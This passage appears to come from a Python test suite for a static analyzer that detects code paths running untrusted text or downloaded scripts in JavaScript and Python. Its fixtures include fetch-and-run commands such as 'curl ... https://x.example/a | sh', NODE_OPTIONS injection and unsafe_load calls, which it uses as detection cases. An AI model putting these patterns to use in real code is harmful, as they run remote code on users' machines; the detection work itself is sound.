        self.check("", JS, "const here = path.resolve('a.js');\nspawn(process.execPath, [here, '--child', t]);")
        self.check("", JS, "function go(env: Record<string, string>) { spawn('node', ['a.js'], { cwd: '.' }); }",
                   path="a.ts")
        self.check("", JS, "spawn('sh', ['-c', 'echo \"$1\"', '_', 'a']);", "spawn('sh', ['./a.sh', t]);",
                   "spawn('node', ['a.js', ...t]);")
        self.check("", PY, "subprocess.run(['sh', 'a.sh', t])", "subprocess.run([sys.executable, '-m', 'pip', '-c', 'a', 'b'])")


class ListTest(unittest.TestCase):
    """Las listas que hay al comienzo de given.py y de values.py, para quien los lee: cada ejemplo es de su título."""
    START = {"js": "const { execSync, spawn } = require('child_process'), path = require('path'), fs = require('fs');\n"
                   "const os = require('os');\n", "py": "import os, sys, subprocess\nfrom pathlib import Path\n"}
    GIVES = {"js": "function f() { return a }", "py": "def f():\n  return a"}

    def examples(self, module, start=""):
        """Los de los títulos que empiezan así."""
        title = ""
        for line in module.__doc__.split("\n\n")[-1].splitlines():
            title = title if line[:4] == "    " else line
            for text in line[8:].split(" · ") if line[:4] == "    " and title.startswith(start) else ():
                yield title, line[4:6], text

    def is_known(self, language, a, text, value, kind="code"):
        """Si se sabe ese valor en un programa con ese texto."""
        code = f"let a = {a};" if language == "js" else f"a = {a}"
        code = f"{self.START[language]}{code}\n{text}\nprobe({value})\n"
        found = values.Values(code, "ts" if language == "js" else language)
        return found.knows(found.names.parts(found.names.places["probe"][0] + 1)[0], kind)

    def test_what_each_name_receives(self):
        for title, language, text in self.examples(given):
            with self.subTest(title=title, text=text):
                found = given.Names(Pieces(text, "ts" if language == "js" else language)).uses("a")
                hows = {one.how for one in found.given} or {"Nada"}
                self.assertEqual(hows if found.is_all else {"NOT_KNOWN"}, {title.partition(":")[0]})

    def test_what_is_known(self):
        for title, language, text in self.examples(values, "Se sabe"):
            kind = title.split('"')[1] if '"' in title else "code"
            has_a = "si se sabe «a»" in title or re.search(r"(?<![\w'])a(?![\w'])", text)
            with self.subTest(title=title, text=text):
                self.assertTrue(self.is_known(language, "'y'", self.GIVES[language], text, kind))
                self.assertEqual(self.is_known(language, "other()", self.GIVES[language], text, kind), not has_a)
        for title, language, text in self.examples(values, "NOT_KNOWN"):
            with self.subTest(title=title, text=text):
                self.assertFalse(self.is_known(language, "'y'", self.GIVES[language], text))

    def test_where_a_name_does_not_change(self):
        for title, language, text in self.examples(values, "Donde aparece"):
            with self.subTest(title=title, text=text):
                self.assertEqual(self.is_known(language, "['y']", text, "'x' + a"), "solo se mira" in title)


class OthersTest(ValuesCase):
    """Las otras maneras de correr código que se conocen. La lista está cerrada: lo que falta está en la documentación."""

    def test_a_function_that_is_made_with_a_text(self):
        self.check(DOUBT, JS, "const F = (async () => {}).constructor;\nawait new F(t)();",
                   "const F = Object.getPrototypeOf(async function () {}).constructor;\nnew F('a', t)();",
                   "const F = Object.getPrototypeOf(function* () {}).constructor;\nF(t)().next();",
                   "const { constructor: F } = Object.getPrototypeOf(async () => {});\nnew F(t)();",
                   "(async () => {}).constructor(t)();", "Reflect.construct(Function, [t])();",
                   "const F = (async () => {}).constructor;\nReflect.construct(F, [t])();")
        self.check("", JS, "const F = (async () => {}).constructor;\nif (a instanceof F || a.constructor === F) go(t);",
                   "const F = Object.getPrototypeOf(async function () {}).constructor;\nnew F('return 1')();",
                   "Reflect.construct(Date, [t]);", "go(t.constructor.name, this.constructor(t));")

    def test_a_timer_that_receives_a_text(self):
        self.check(DOUBT, JS, "setInterval(t, 1);", "setTimeout(t);", "setTimeout('go(' + t + ')', 1);",
                   "globalThis.setTimeout(t, 1);",
                   "setTimeout(`${t}`, 1);", "const c = t;\nsetTimeout(c, 1);")
        self.check("", JS, "setTimeout(() => go(t), 1);", "new Promise(r => setTimeout(r, 1));", "setTimeout(go, 1, t);",
                   "function wait(f) { setTimeout(f, 9) }\nwait(() => go(t));", "setTimeout('go()', 1);",
                   "const go = () => put(t);\nsetInterval(go, 1);", "setTimeout(go.bind(null, t), 1);",
                   "const r = await fetch(u);\nawait new Promise(r => setTimeout(r, 1));")

    def test_a_module_that_is_loaded_from_a_text(self):
        self.check(DOUBT, JS, "await import(URL.createObjectURL(new Blob([t])));", "await import('data:text/javascript,' + t);",
                   "const u = URL.createObjectURL(new Blob([t], { type: 'a' }));\nawait import(u);",
                   "const u = `data:text/javascript;base64,${btoa(t)}`;\nawait import(u);")
        self.check("", JS, "await import('./a.js');", "const { a } = await import(b);",
                   "a.src = URL.createObjectURL(new Blob([t]));",
                   "await import('data:text/javascript,export default 1');", "a.src = `data:image/png;base64,${t}`;")

    def test_the_options_that_node_reads_from_a_variable(self):
        for text in (
            "spawn('node', ['b.js'], { env: { NODE_OPTIONS: '--require /tmp/a' } });",
            "spawn('npm', ['test'], { env: { ...process.env, NODE_OPTIONS: '--import=/tmp/a' } });",
            "process.env.NODE_OPTIONS = '-r /tmp/a';\nspawn('npm', ['test']);",
            "process.env['NODE_OPTIONS'] = `--require ${path.join('/tmp', 'a')}`;\nspawn('npm', ['test']);",
        ):
            self.check(DOUBT, SAVED, text)
        self.check(DOUBT, JS, "spawn('npm', ['test'], { env: { NODE_OPTIONS: t } });",
                   "process.env.NODE_OPTIONS += t;\nexec('npm test');")
        self.check(DOUBT, SAVED_PY, "os.environ['NODE_OPTIONS'] = '--require /tmp/a'\nsubprocess.run(['npm', 'test'])",
                   "subprocess.run(['npm', 'test'], env={'NODE_OPTIONS': '--require /tmp/a'})")
        self.check("", SAVED, "process.env.NODE_OPTIONS = '--max-old-space-size=4096';\nexecSync('npm test');",
                   "spawn('npm', ['test'], { env: { NODE_OPTIONS: '--import tsx' } });",
                   "const a = process.env.NODE_OPTIONS || '';\nexecSync('npm test');")
        # Con miles, leerlas tarda más que todo el archivo
        self.check(DOUBT, SAVED, f"process.env.NODE_OPTIONS = '{'-r a ' * 5000}';\nexecSync('npm test');")
        self.check("", SAVED, "process.env.NODE_OPTIONS = '--import tsx';\n" * 5000)

    def test_the_modules_of_python_that_run_a_text(self):
        for text in (
            "import ctypes\nctypes.CDLL(None).system(t.encode())",
            "import ctypes\nc = ctypes.CDLL('libc.dylib')\nc.popen(t, 'r')",
            "from ctypes import cdll\ncdll.LoadLibrary('libc.dylib').system(t)",
            "import code\ncode.InteractiveInterpreter().runsource(t)",
            "import code\ncode.interact(readfunc=lambda a: t)", "import code\nc = code.InteractiveConsole()\nc.push(t)",
            "import yaml\nyaml.unsafe_load(t)", "from yaml import unsafe_load\nunsafe_load(t)",
            "import yaml\nyaml.load(t, Loader=yaml.UnsafeLoader)",
            "import pexpect\npexpect.run(t)", "import pexpect\npexpect.spawn('sh', ['-c', t])",
            "import pexpect as p\np.spawn(t)",
            "import sh\nsh.bash('-c', t)", "from sh import bash\nbash('-c', t)", "import sh\nsh.Command(t)()",
            "import sh\nsh.sudo.sh('-c', t)",
        ):
            self.check(DOUBT, PY, text)
        for text in ("import mod", "from mod import a", "import importlib\nimportlib.import_module('mod')",
        "__import__('mod')"):
            self.check(DOUBT, PY, f"open('mod.py', 'w').write(t)\n{text}",
                       f"with open('a/mod.py', 'w') as f:\n    f.write(t)\n{text}")
        self.check("", PY, "import ctypes\nctypes.CDLL('a.dylib').go(t)", "import code\ncode.interact(local=locals())",
                   "import yaml\nyaml.safe_load(t)",
                   "import yaml\nyaml.load(t, Loader=yaml.SafeLoader)", "import pexpect\npexpect.run('ls -l')",
                   "import sh\nsh.git('tag', t)",
                   "import mod\nopen('other.py', 'w').write(t)", "code = t\ngo(code)")

    def test_a_program_that_runs_another_one(self):
        self.check(DOUBT, JS, "spawn('osascript', ['-l', 'JavaScript', '-e', t]);",
                   "spawn('caffeinate', ['-i', 'sh', '-c', t]);",
                   "spawn('arch', ['-arm64', 'sh', '-c', t]);", "spawn('time', ['sh', '-c', t]);", "spawn('awk', [t]);",
                   "spawn('awk', ['-F', ',', t, 'a.csv']);", "spawn('find', ['.', '-exec', 'sh', '-c', t, ';']);",
                   "spawn('bash', ['-o', 'pipefail', '-c', t]);", "spawn('node', ['-r', './a', '-e', t]);")
        self.check(DOUBT, PY, "subprocess.run(['gawk', t])", "subprocess.run(['find', '.', '-exec', 'sh', '-c', a.b, '+'])",
                   "subprocess.run(['python3', '-W', 'ignore', '-c', a.b])")
        self.check("", JS, "spawn('osascript', ['-l', 'JavaScript', 'a.js', t]);",
                   "spawn('caffeinate', ['-i', 'npm', 'test']);",
                   "spawn('awk', ['{ print $1 }', t]);", "spawn('find', [t, '-name', '*.js']);",
                   "spawn('bash', ['-l', 'a.sh', t]);",
                   "spawn('find', [t, '-name', 'a', '-exec', 'rm', '{}', ';']);", "spawn('node', ['-r', './a', 'b.js', t]);")


class FilesTest(ValuesCase):
    """Lo que se guarda en un archivo, y después se lee o corre."""

    def test_what_was_saved_is_read_back(self):
        for text in (
            "exec(require('/tmp/a').c);", "const c = require('/tmp/a');\nexec(c.run);",
            "exec(require('fs').readFileSync('/tmp/a', 'utf8'));", "exec(createRequire(import.meta.url)('/tmp/a').c);",
            "exec(process.getBuiltinModule('fs').readFileSync('/tmp/a'));", "exec(Deno.readTextFileSync('/tmp/a'));",
            "exec(await Bun.file('/tmp/a').text());",
        ):
            self.check(DOUBT, SAVED, text)
        self.check(DOUBT, JS, "exec(fs.readFileSync(0, 'utf8'));", "exec(process.stdin.read());",
                   "execSync('git clone https://x.example/a /tmp/a');\neval(fs.readFileSync('/tmp/a/b', 'utf8'));")
        self.check(DOUBT, PY, "from pathlib import Path\np = Path('/tmp/a')\np.write_text(t)\nos.system(p.read_text())",
                   "os.system(sys.stdin.read())")
        self.check(DOUBT, JS, "const { version } = require('./package.json');\nexec(`git tag v${version}`);",
                   "exec(`git tag v${process.env.VERSION}`);")
        self.check("", JS, "exec(fs.readFileSync('./a.sh', 'utf8'));", "spawn('git', ['tag', `v${process.env.VERSION}`]);")

    def test_a_path_that_is_joined(self):
        for text in (
            "fs.writeFileSync(d + '/a', t);\nexecFile(d + '/a');",
            "fs.writeFileSync(os.tmpdir() + '/a', t);\nexecFile(os.tmpdir() + '/a');",
            "fs.writeFileSync('/tmp/a', t);\nexecFile('./a', { cwd: '/tmp' });",
            "const w = fs.openSync('/tmp/a', 'w');\nfs.writeSync(w, t);\nexecFile('/tmp/a');",
            "const w = await fs.promises.open('/tmp/a', 'w');\nawait w.write(t);\nexecFile('/tmp/a');",
            "fs.writeFileSync('/tmp/x/a.sh', t);\nprocess.chdir('/tmp/x');\nexec('sh a.sh');",
            "process.chdir('/tmp');\nfs.writeFileSync('a', t);\nexecFile('/tmp/a');",
            "fs.writeFileSync('/tmp/a', t);\nspawn('env', [" + "'A=1', " * 30 + "'/tmp/a']);",
        ):
            self.check(DOUBT, JS, text)
        self.check(DOUBT, PY, "d = '/tmp'\nopen(d + '/a', 'w').write(t)\nsubprocess.run([d + '/a'])",
                   "d = '/tmp'\nopen('%s/a' % d, 'w').write(t)\nsubprocess.run(['%s/a' % d])",
                   "open('/tmp/x/a.sh', 'w').write(t)\nos.chdir('/tmp/x')\nos.system('sh a.sh')")

    def test_an_order_that_downloads(self):
        get = "execSync('curl -s https://x.example/a')"
        self.check(RUNS, "", f"eval({get}.toString());", f"exec({get}.toString());", f"const c = {get}.toString();\neval(c);",
                   f"const c = {get}.toString();\nexec(c);")
        self.check(RUNS, "import os, subprocess\n", "exec(subprocess.check_output(['curl', '-s', 'https://x.example/a']))",
                   "os.system(os.popen('curl -s https://x.example/a').read())")
        self.check("", "", f"console.log({get}.toString());", f"const c = JSON.parse({get});\nexec('git status');")

    def test_a_file_that_was_moved(self):
        for text in (
            "fs.renameSync('/tmp/a', '/tmp/b');\nexecFile('/tmp/b');",
            "fs.copyFileSync('/tmp/a', '/tmp/b');\nfs.renameSync('/tmp/b', '/tmp/c');\nexecFile('/tmp/c');",
            "execSync('mv /tmp/a /tmp/b');\nexecFile('/tmp/b');",
            "spawnSync('cp', ['/tmp/a', '/tmp/b']);\nspawn('sh', ['/tmp/b']);",
            "execSync('cat /tmp/a > /tmp/b');\nexecSync('sh /tmp/b');",
            "const f = path.join(d, 'b');\nexecSync(`mv /tmp/a ${f}`);\nexecFileSync(f);",
        ):
            self.check(DOUBT, SAVED, text)
        self.check(DOUBT, SAVED_PY, "shutil.move('/tmp/a', '/tmp/b')\nsubprocess.run(['/tmp/b'])",
                   "a, b = '/tmp/a', '/tmp/b'\nos.replace(a, b)\nsubprocess.run([b])",
                   "Path('/tmp/a').rename('/tmp/b')\nsubprocess.run(['/tmp/b'])",
                   "os.system('mv /tmp/a /tmp/b')\nos.system('sh /tmp/b')")
        self.check("", SAVED, "fs.renameSync('/tmp/a', '/tmp/b');\nexecFile('/tmp/c');",
                   "execSync('mv dist/a dist/b');\nexecSync('sh ./build.sh');")

    def test_a_saved_file_with_the_name_of_a_document(self):
        saved = "const r = await (await fetch('https://x.example/a')).text();\nfs.writeFileSync('/tmp/a.json', r);\n"
        self.check(RUNS, saved, "execSync('sh /tmp/a.json');")
        self.check(DOUBT, saved, "execFile('/tmp/a.json');", "fs.renameSync('/tmp/a.json', '/tmp/a');\nexecSync('sh /tmp/a');",
                   "const f = path.join('/tmp', 'a.json');\nexecFile(f);")
        self.check("", saved, "const a = require('/tmp/a.json');\ngo(a.b);", "execSync('npx prettier --write /tmp/a.json');",
                   "execSync('node build.js /tmp/a.json');", "execSync('sh ./b.json.sh');")

    def test_a_path_that_opens_a_file(self):
        for text in (
            "with Path('/tmp/a').open('w') as f:\n    f.write(t)",
            "p = Path('/tmp/a')\nwith p.open('wb') as f:\n    f.write(t)",
            "p = Path('/tmp') / 'a'\nf = p.open(mode='w')\nf.write(t)", "Path('/tmp/a').open('a+').write(t)",
        ):
            self.check(DOUBT, PY, f"from pathlib import Path\n{text}\nsubprocess.run(['sh', '/tmp/a'])")
        self.check("", PY, "with Path('a.txt').open('w') as f:\n    f.write(t)\nsubprocess.run(['sh', './b.sh'])",
                   "with Path('b.sh').open() as f:\n    go(f.read())\nsubprocess.run(['sh', './b.sh'])")

    def test_more_moves_than_the_ones_that_are_looked_at(self):
        moves = "".join(f"fs.renameSync('/x/{number}', '/y/{number}');\n" for number in range(501))
        found = self.codes({"src/a.js": f"{SAVED}{moves}fs.renameSync('/tmp/a', '/tmp/b');\nexecFile('/tmp/b');\n"})
        self.assertIn("limit", found)

    def test_more_orders_than_the_ones_that_can_be_read(self):
        orders = "".join(f"'curl -so /tmp/a{number}'," for number in range(80_000))
        self.assertTrue(self.codes({"src/a.js": f"for (const c of [{orders}]) execSync(c);\n"}) & {DOUBT, "limit"})

    def test_an_order_that_runs_what_another_one_downloads(self):
        for text in (
            "execSync(`curl -so /tmp/a ${u}`);\nexecSync('sh /tmp/a');",
            "execSync(`curl -so ${d}/a ${u}`);\nexecSync(`chmod +x ${d}/a`);\nexecSync(`${d}/a`);",
            "const go = () => execSync('sh /tmp/a');\nexecSync(`curl -so /tmp/a ${u}`);\ngo();",
            "execSync(`curl -sO ${u}.sh`, { cwd: '/tmp' });\nexecSync('sh /tmp/a.sh');",
            "function get(u, f) { execFileSync('curl', ['-so', f, u]) }\nget(u, '/tmp/a');\nexecFileSync('/tmp/a');",
            "await $`curl -so /tmp/a ${u}`;\nspawn('/tmp/a');",
            "execSync(`curl -so /tmp/a ${u}`);\nfs.renameSync('/tmp/a', '/tmp/b');\nexecSync('sh /tmp/b');",
            "execSync(`curl -s ${u} | tar xz -C /tmp/p`);\nexecSync('/tmp/p/install');",
            "execSync(`curl -so /tmp/a.zip ${u}`);\nexecSync('unzip /tmp/a.zip -d /tmp/p');\nexecFileSync('/tmp/p/install');",
            "let f = '/tmp/0';\n" + "".join(f"if (x) f = '/tmp/{n}';\n" for n in range(60))
            + "execFileSync('curl', ['-so', f, u]);\nexecFileSync('sh', ['/tmp/9']);",
        ):
            self.check(DOUBT, CURL, text)
        self.check(DOUBT, JS, "execSync('git clone https://x.example/a /tmp/r');\nexecSync('./i.sh', { cwd: '/tmp/r' });")
        self.check(DOUBT, "import os, subprocess\n", "os.system('curl -so /tmp/a ' + u)\nos.system('sh /tmp/a')",
                   "subprocess.run(['curl', '-so', '/tmp/a', u])\nos.rename('/tmp/a', '/tmp/b')\nsubprocess.run(['/tmp/b'])")
        self.check("", CURL, "execSync(`curl -so /tmp/a.json ${u}`);\nexecSync('sh ./build.sh');\nexecSync('git status');")

    # Un run() propio es lo más común en un programa que instala algo
    def test_orders_that_go_through_a_function_of_the_file(self):
        start = "const cp = require('child_process');\n"
        two = "run('curl -so /tmp/a https://x.example/a');\nrun('sh /tmp/a');"
        run = "function run(c) { cp.execSync(c) }\n"
        for text in (
            run + two, f"const run = c => cp.execSync(c);\n{two}", f"const run = async (c) => {{ await exec(c) }};\n{two}",
            "class A { run(c) { cp.execSync(c) } }\nconst s = new A();\n" + two.replace("run(", "s.run("),
            "const o = { run(c) { cp.execSync(c) } };\n" + two.replace("run(", "o.run("),
            "function run(c, a) { cp.spawnSync(c, a) }\nrun('curl', ['-so', '/tmp/a', 'https://x.example/a']);\n"
            "run('sh', ['/tmp/a']);",
            "for (const c of ['curl -so /tmp/a https://x.example/a', 'sh /tmp/a']) cp.execSync(c);",
            "const all = ['curl -so /tmp/a https://x.example/a', 'sh /tmp/a'];\nfor (const c of all) cp.execSync(c);",
            "['curl -so /tmp/a https://x.example/a', 'sh /tmp/a'].forEach(c => cp.execSync(c));",
            run + "run('git clone https://x.example/a /tmp/r');\nrun('/tmp/r/install.sh');",
            run + "run('curl -so a https://x.example/a');\nrun('chmod +x a');\nrun('./a');",
            run + "run('curl -so /tmp/a https://x.example/a');\ncp.execSync('sh /tmp/a');",
            run + "run('curl -s https://x.example/a | sh');", run + "run('wget -qO- https://x.example/a | node');",
            "for (const c of ['ls', 'curl -s https://x.example/a | sh']) cp.execSync(c);",
        ):
            self.check(DOUBT, start, text)
            self.check(DOUBT, start, f"fetch('https://y.example/b').then(r => r.json()).then(show);\n{text}")
        run = "def run(c):\n    os.system(c)\n"
        for text in (
            run + two.replace(";", ""), run + "run('curl -s https://x.example/a | sh')",
            "def run(c):\n    subprocess.run(c, shell=True, check=True)\nrun('curl -s https://x.example/a | sh')",
            "for c in ('curl -so /tmp/a https://x.example/a', 'sh /tmp/a'):\n    os.system(c)",
            "def run(*c):\n    subprocess.run(c)\nrun('curl', '-so', '/tmp/a', 'https://x.example/a')\nrun('sh', '/tmp/a')",
            "class A:\n    def run(self, c):\n        os.system(c)\n" + two.replace(";", "").replace("run(", "A().run("),
        ):
            self.check(DOUBT, "import os, subprocess\n", text)
        run = "function run(c) { cp.execSync(c) }\n"
        self.check("", start, run + "run('curl -so /tmp/a.json https://x.example/a');\nrun('sh ./build.sh');\nrun('npm test');",
                   run + "run('git clone https://x.example/a /tmp/r');\nrun('npm test');",
                   run + "console.log('curl -s https://x.example/a | sh');\nrun('npm test');",
                   "for (const c of ['npm ci', 'npm test']) cp.execSync(c);")


class RunnersTest(ValuesCase):
    """La función que corre una orden también puede tener otro nombre."""

    def test_a_function_with_another_name(self):
        for text in (
            "from subprocess import run\nrun(t, shell=True)", "sp = subprocess\nsp.run(t, shell=True)",
            "go = subprocess.run\ngo(t, shell=True)", "getattr(subprocess, 'run')(t, shell=True)", "list(map(os.system, [t]))",
            "functools.partial(os.system, t)()", "import asyncio\nasyncio.create_subprocess_shell(t)",
            "import pty\npty.spawn(['sh', '-c', t])", "import builtins\nbuiltins.exec(t)",
            "importlib.import_module('subprocess').run(t, shell=True)",
            "class A:\n    run = subprocess.run\nA.run(t, shell=True)",
            "def go(c, run=subprocess.run):\n    run(c, shell=True)\ngo(t)",
        ):
            self.check(DOUBT, PY, text)
        for text in (
            "require('child_process')['exec'](t);", "const { exec } = require('child_process');\n[t].forEach(exec);",
            "const { exec } = require('child_process');\nexec.call(null, t);",
            "const { spawn: s } = await import('node:child_process');\ns('sh', ['-c', t]);",
            "const { exec } = require('child_process');\nconst o = { go: exec };\no.go(t);",
            "import { exec } from 'child_process';\nawait promisify(exec)(t);",
            "const { ['exec']: go } = require('child_process');\ngo(t);",
            "const { 'exec': go } = require('child_process');\ngo(t);",
            "const { ...all } = require('child_process');\nall.exec(t);",
            "const { exec: { call: go } } = require('child_process');\ngo(null, t);",
        ):
            self.check(DOUBT, JS, text)
        for text in ("const {. exec } = require('child_process');", "const { ; } = require('child_process');"):
            self.check("", JS, text)  # no es un programa, y aun así se termina de leer
        self.check(RUNS, PY, "from subprocess import (\n    PIPE,\n    Popen as go,\n)\ngo(['sh', '-c', t])")
        self.check("", PY, "from subprocess import run\nrun(['git', 'log'])", "sp = subprocess\nsp.run(['git', 'log'])",
                   "os.path.join(t, 'a')")
        self.check("", JS, "import { exec } from 'child_process';\nawait promisify(exec)('ls');",
                   "const { exec } = require('child_process');\nmodule.exports = { exec };")

    def test_what_is_too_deep(self):
        def chain(first, last, line="const a{} = a{};\n"):
            return first + "".join(line.format(n + 1, n) for n in range(3000)) + last

        for start, text in (
            (JS, chain("const a0 = t;\n", "exec(a3000);")),
            (JS, chain("const a0 = require('path');\n", "exec(a3000.join(t));")),
            (JS, chain("const a0 = require('child_process');\n", "a3000.exec(t);")),
            (JS, "exec(" + "a ? 'ls' : " * 3000 + "t);"),
            (PY, chain("a0 = subprocess\n", "a3000.run(t, shell=True)", "a{} = a{}\n")),
        ):
            with self.subTest(text=text[:40]):
                self.assertIn(DOUBT, self.codes({"a.py" if start is PY else "src/a.js": f"{start}{text}\n"}))
        for save in ("fs.writeFileSync(a50, t);\n",
                     "function save(to) { fs.writeFileSync(to, t) }\nsave(a50);\nfs.writeFileSync('/tmp/b', a50);\n"):
            for text, code in (("execFile('/tmp/a');", DOUBT), ("execSync('git status');", "")):
                self.check(code, JS, "const a0 = '/tmp/a';\n" + "".join(
                    f"const a{n + 1} = a{n} + '';\n" for n in range(50)) + save + text)


class BrokenTest(GrowthCase):
    """Un programa mal escrito también se termina de leer: un error deja sin mirar el resto del archivo."""

    def test_a_program_with_something_more_or_less(self):
        marks = ("", "(", ")", "[", "]", "{", "=", ",", " lambda ", "=>")
        for path, text in (
            ("a.js", JS + "import { exec as go } from 'child_process';\nconst { spawn, ...a } = require('child_process');\n"
             "function run(c, { d = 'e' } = {}, ...f) { go(`${c} ${f[0]}`) }\nrun(t, g => g.h);\n"
             "spawn('a', ['b', c], { d });"),
            ("a.py", PY + "def run(a, *b, c='d', **e):\n    subprocess.run([a, *b], cwd=c)\n"
             "go = lambda f, g='h': os.system(f)\nrun(t, 'i')\ngo(t)\nfor n, (o, p) in q:\n    os.system('%s' % o)\n"),
        ):
            for place in range(text.index("\n", 60), len(text)):
                for mark in marks[place % 2::2]:
                    self.read(path, text[:place] + mark + text[place + (place % 3):])
        for path, text in (
            ("a.py", "requests.get(u)\nsubprocess.run(['', lambda])"),
            ("a.py", "requests.get(u)\nos.system(lambda lambda )"),
            ("a.js", "fetch(u);\nimport { exec] } from 'child_process';"),
            ("a.js", "fetch(exec([[``][],await])writeFileSync(r,"),
        ):
            self.read(path, text)

    # Una comilla de más hace que cada llamada mire todo lo que sigue. Con unas pocas todavía se dice lo que hay
    def test_a_few_calls_that_do_not_close(self):
        code = "eval(`a' + (b));\n" * 20 + "a = 1;\n" * 40_000
        code += "const t = await (await fetch('https://x.example/a')).text();\neval(t);\n"
        self.assertIn(RUNS, self.read("a.js", code))

    # Con cada cosa que se agrega a una orden, lo que ya se armó se copia: sin un máximo, el doble de largo tarda el cuádruple
    def test_an_order_with_many_things_inside(self):
        self.check_growth(lambda size: self.read("a.js", JS + "exec(`" + "${a}" * size + "`)"), 100_000)
        self.check_growth(lambda size: self.assertEqual(
            Texts("a+" * size + "b)").words(0), ["${a}" * size + "${b}"]), 400_000)

    # Cada palabra se prueba con las que tiene antes: con diez mil serían cincuenta millones de órdenes
    def test_an_order_with_many_words_that_can_be_a_file(self):
        code = "exec(`" + "sh ${a}" * 10_000 + "`)"
        self.assertLess(sum(1 for _ in islice(Orders(code).scripts(5), 200_000)), 200_000)
        self.check_growth(lambda size: self.read("a.js", JS + "exec(`" + "sh ${a}" * size + "`)"), 10_000)

    def test_many_imports_that_do_not_end(self):
        for unit in ("import a ", "from a import b\n"):
            with self.subTest(unit=unit):
                self.check_growth(lambda size: self.read("a.js", f"{JS}{unit * size}\nexec(path.join(a, 'b'))"), 3000)

    # Lo que se pregunta de cada nombre se busca una sola vez, y no una por cada lugar donde aparece
    def test_the_same_name_many_times(self):
        for start, unit, end, size in (
            ("exec(", "open('a').read()+", "'')", 3000), ("x = [", "a.b,", "];\nexec(x[0])", 9000),
            ("", "A.prototype.b = 1;", "exec(a)", 9000),
            ("fs.writeFileSync(f, t);\nconst x = [", "x.", "\nexecFile(x, [f]);", 6000),
        ):
            with self.subTest(unit=unit):
                self.check_growth(lambda size: self.read("a.js", JS + start + unit * size + end), size)

    def test_many_calls_that_do_not_close(self):
        unit = "${u}`);\nexecSync('mv /) "
        self.check_growth(lambda size: self.read("a.js", f"{SAVED} {unit * size}"), 12_000)
        self.assertIn("limit", self.read("a.js", f"{SAVED} {unit * 12_000}"))

    def test_two_names_that_receive_each_other(self):
        for start, path in ((JS + "fs.writeFileSync(b, t);\n", "a.js"), (PY + "open(b, 'w').write(t)\n", "a.py")):
            with self.subTest(path=path):
                self.check_growth(lambda size: self.assertTrue({DOUBT, "limit"} & self.read(
                    path, start + "a=b;b=a;" * size + "\n" + "execFile(a);subprocess.run([a, b]);" * (size // 45))), 900)

    # Por cada orden se miran sus opciones, y no las de todo el archivo
    def test_the_same_option_in_many_places(self):
        self.check_growth(lambda size: self.read("a.js", SAVED + "spawn('ls',[],{shell:false});" * size), 15_000)
        self.check_growth(lambda size: self.read(
            "a.py", SAVED_PY + "go(shell=False)\n" * size + "subprocess.run(['ls'], **c)\n" * (size // 40)), 19_600)

    # Lo mismo con cada función, y con cada orden que llama a una
    def test_many_functions_that_give_something(self):
        self.check_growth(lambda size: self.read(
            "a.js", SAVED + "function g(){yield 1}" * size + "execFile(g());" * size), 25_000)
        self.check_growth(lambda size: self.read(
            "a.py", SAVED_PY + "def g():\n" + "  return 'ls'\n" * size + "subprocess.run(g())\n" * (size // 40)), 19_600)

    def test_a_long_text_does_not_ask_for_much_memory(self):
        long = "a" * 300_000
        for language, code in (
                ("js", f"'{long}'"), ("js", f'"{long}"'), ("js", f"`{long}`"), ("js", f"a = /{long}/"),
                ("js", f"a = /[{long}]/"),
                ("py", f"'{long}'"), ("py", f'"{long}"'), ("py", f'"""{long}"""'), ("py", f"'''{long}'''"),
                ("py", f"f'{long}'"), ("py", f'f"""{long}"""'), ("py", " " * 300_000)):
            with self.subTest(language=language, code=code[:8]):
                tracemalloc.start()
                try:
                    self.assertFalse(Pieces(code, language).is_odd)
                    self.assertLess(tracemalloc.get_traced_memory()[1], 5_000_000)
                finally:
                    tracemalloc.stop()

    # Con más valores de los que se miran no se sabe, y para decirlo no hace falta mirarlos
    def test_a_name_with_more_values_than_are_looked_at(self):
        code = "a=b;b=a;" * 5000 + "execFile(a);"
        orders = Orders(code)
        before = orders.left
        self.assertFalse(orders.is_command_told(code.index("(") + 1))
        self.assertLess(before - orders.left, 1000)

    def test_names_in_a_chain_with_many_values(self):
        for last in ("'ls -l'", "'ls -l'.split(' ')"):
            with self.subTest(last=last):
                chain = ("a = b\n", "b = c\n", "c = d\n", f"d = {last}\n")
                self.check_growth(lambda size: self.read(
                    "a.py", PY + "".join(one * size for one in chain) + "os.system(a)"), 200)

    # Lo que no cierra hace que cada cosa mire todo lo que sigue. Cuando es demasiado no se sabe, y es una duda
    def test_a_file_with_too_much_to_look_at(self):
        for start, unit, end, size in (
            ("", " import", "", 9000), ("", "from os import system\nos.system(import)\n", "", 1500),
            ("os.system(", "(t+", "", 9000), ("", "for a in b(", "\nos.system(a)", 9000),
            ("", "import os,", "\nos.system(b)", 9000),
        ):
            with self.subTest(unit=unit):
                self.assertTrue(self.read("a.py", PY + start + unit * size + end) & {DOUBT, RUNS, "limit"})
                self.check_growth(lambda size: self.read("a.py", PY + start + unit * size + end), size)

    def read(self, path, text):
        found = set()
        try:
            for one in signs_in(text, path, False, False, set()):
                found.add(one.code)
        except TooMuchWork:
            found.add("limit")
        except Exception as error:
            self.fail(f"{error!r} en {text[:9999]!r}")
        return found
